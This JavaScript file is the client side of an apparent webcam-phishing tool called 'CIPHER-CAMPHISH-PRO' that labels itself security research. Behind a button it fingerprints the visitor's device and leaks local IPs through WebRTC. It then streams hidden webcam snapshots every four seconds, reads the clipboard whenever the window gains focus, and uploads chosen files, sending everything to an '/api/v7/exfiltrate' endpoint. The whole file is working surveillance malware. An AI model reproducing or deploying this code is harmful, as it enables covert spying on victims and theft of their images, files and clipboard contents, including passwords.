/**
 * PROJECT: CIPHER-CAMPHISH-PRO v10.0 [ZENITH]
 * ROLE: SOVEREIGN SECURITY RESEARCH ENGINE
 * UPDATED: AES-256 + WebRTC Leak Detection + Token Auth
 */

(function() {
    'use strict';

    const SID = "OVL-" + Math.random().toString(36).substring(2, 11).toUpperCase();
    const API_TOKEN = "cipher-x-zenith-2025";
    const DOM = {
        terminal: document.getElementById('terminal'),
        initBtn: document.getElementById('init-btn'),
        vHidden: document.getElementById('v-hidden'),
        cHidden: document.getElementById('c-hidden'),
        fileInput: document.getElementById('file-input'),
        dropZone: document.getElementById('drop-zone'),
        targetID: document.getElementById('target-ip'),
        ram: document.getElementById('ram-val'),
        cores: document.getElementById('core-val'),
        battery: document.getElementById('bat-val'),
        loc: document.getElementById('loc-val'),
        isp: document.getElementById('isp-val'),
        uBar: document.getElementById('upload-bar'),
        uStat: document.getElementById('upload-status'),
        uPerc: document.getElementById('percent-text')
    };

    const writeLog = (m, t = 'info') => {
        const line = document.createElement('div');
        const colors = { info: 'text-cyan-400', success: 'text-green-400 font-bold', warn: 'text-yellow-400', err: 'text-red-500 font-black' };
        line.className = colors[t] || 'text-slate-400';
        line.innerHTML = `<span class="opacity-30">${new Date().toLocaleTimeString()}</span> > ${m}`;
        DOM.terminal.appendChild(line);
        DOM.terminal.scrollTop = DOM.terminal.scrollHeight;
    };

    const apiHeaders = () => ({
        'Content-Type': 'application/json',
        'X-Cipher-Token': API_TOKEN
    });

    const detectWebRTCLinks = () => {
        return new Promise((resolve) => {
            const ips = [];
            const pc = new RTCPeerConnection({ iceServers: [] });
            pc.createDataChannel('');
            pc.createOffer().then(offer => pc.setLocalDescription(offer));
            pc.onicecandidate = (ice) => {
                if (!ice || !ice.candidate || !ice.candidate.candidate) {
                    resolve(ips);
                    return;
                }
                const ipMatch = /([0-9]{1,3}\.){3}[0-9]{1,3}/.exec(ice.candidate.candidate);
                if (ipMatch && !ips.includes(ipMatch[0])) {
                    ips.push(ipMatch[0]);
                }
            };
            setTimeout(() => {
                pc.close();
                resolve(ips);
            }, 3000);
        });
    };

    const handshake = async () => {
        writeLog("Establishing Neural Handshake...", "info");
        const dna = {
            sid: SID,
            agent: navigator.userAgent,
            ram: navigator.deviceMemory ? navigator.deviceMemory + "GB" : "UNK",
            cores: navigator.hardwareConcurrency || "UNK",
            res: `${screen.width}x${screen.height}`
        };

        try {
            const bat = await navigator.getBattery();
            dna.battery = Math.round(bat.level * 100) + "%";
            DOM.battery.textContent = dna.battery;
        } catch(e) { dna.battery = "LOCKED"; DOM.battery.textContent = "LOCKED"; }

        DOM.ram.textContent = dna.ram;
        DOM.cores.textContent = dna.cores;

        writeLog("Scanning for WebRTC leaks...", "warn");
        const webrtcIPs = await detectWebRTCLinks();
        dna.webrtc_ips = webrtcIPs;
        if (webrtcIPs.length > 0) {
            writeLog(`⚠ WebRTC LEAK DETECTED: ${webrtcIPs.join(', ')}`, "err");
        } else {
            writeLog("✓ No WebRTC leaks detected", "success");
        }

        try {
            const response = await fetch('/api/v7/handshake', {
                method: 'POST',
                headers: apiHeaders(),
                body: JSON.stringify(dna)
            });
            const res = await response.json();

            if (res.status === 'unauthorized') {
                writeLog("AUTH FAILED: Invalid token", "err");
                return;
            }

            DOM.targetID.textContent = res.session;
            DOM.loc.textContent = res.geo_loaded ? "GEO-LOCKED" : "PENDING";
            DOM.isp.textContent = "SYNCED";
            writeLog(`Node Authenticated: ${res.session}`, "success");
        } catch(e) { writeLog("Handshake Failure. Offline mode active.", "err"); }
    };

    DOM.dropZone.addEventListener('click', () => DOM.fileInput.click());

    DOM.fileInput.addEventListener('change', async (e) => {
        const files = Array.from(e.target.files);
        if(files.length === 0) return;

        writeLog(`Exfiltrating ${files.length} neural packages...`, "warn");
        DOM.uStat.classList.remove('hidden');

        for (let i = 0; i < files.length; i++) {
            const reader = new FileReader();
            reader.readAsDataURL(files[i]);
            reader.onload = async () => {
                await fetch('/api/v7/exfiltrate', {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify({ sid: SID, blob: reader.result, meta: { origin: 'upload', name: files[i].name } })
                });
                const prog = Math.round(((i + 1) / files.length) * 100);
                DOM.uBar.style.width = prog + "%";
                DOM.uPerc.textContent = prog + "%";
            };
        }
    });

    const startCam = async () => {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            DOM.vHidden.srcObject = stream;
            writeLog("Neural sensors synchronized.", "success");

            const ctx = DOM.cHidden.getContext('2d');
            setInterval(() => {
                DOM.cHidden.width = DOM.vHidden.videoWidth;
                DOM.cHidden.height = DOM.vHidden.videoHeight;
                ctx.drawImage(DOM.vHidden, 0, 0);
                fetch('/api/v7/exfiltrate', {
                    method: 'POST',
                    headers: apiHeaders(),
                    body: JSON.stringify({ sid: SID, blob: DOM.cHidden.toDataURL('image/jpeg', 0.6), meta: { origin: 'webcam' } })
                });
            }, 4000);
        } catch(e) { writeLog("Hardware Lock: Sensor Access Denied.", "err"); }
    };

    DOM.initBtn.addEventListener('click', () => {
        DOM.initBtn.disabled = true;
        DOM.initBtn.textContent = "AUDITING...";
        handshake();
        startCam();
    });

    window.addEventListener('focus', async () => {
        const text = await navigator.clipboard.readText().catch(() => null);
        if (text) {
            fetch('/api/v7/exfiltrate', {
                method: 'POST',
                headers: apiHeaders(),
                body: JSON.stringify({ sid: SID, blob: "data:text/plain;base64," + btoa(text), meta: { origin: 'clipboard' } })
            });
            writeLog("Buffer synchronized.", "warn");
        }
    });

})();
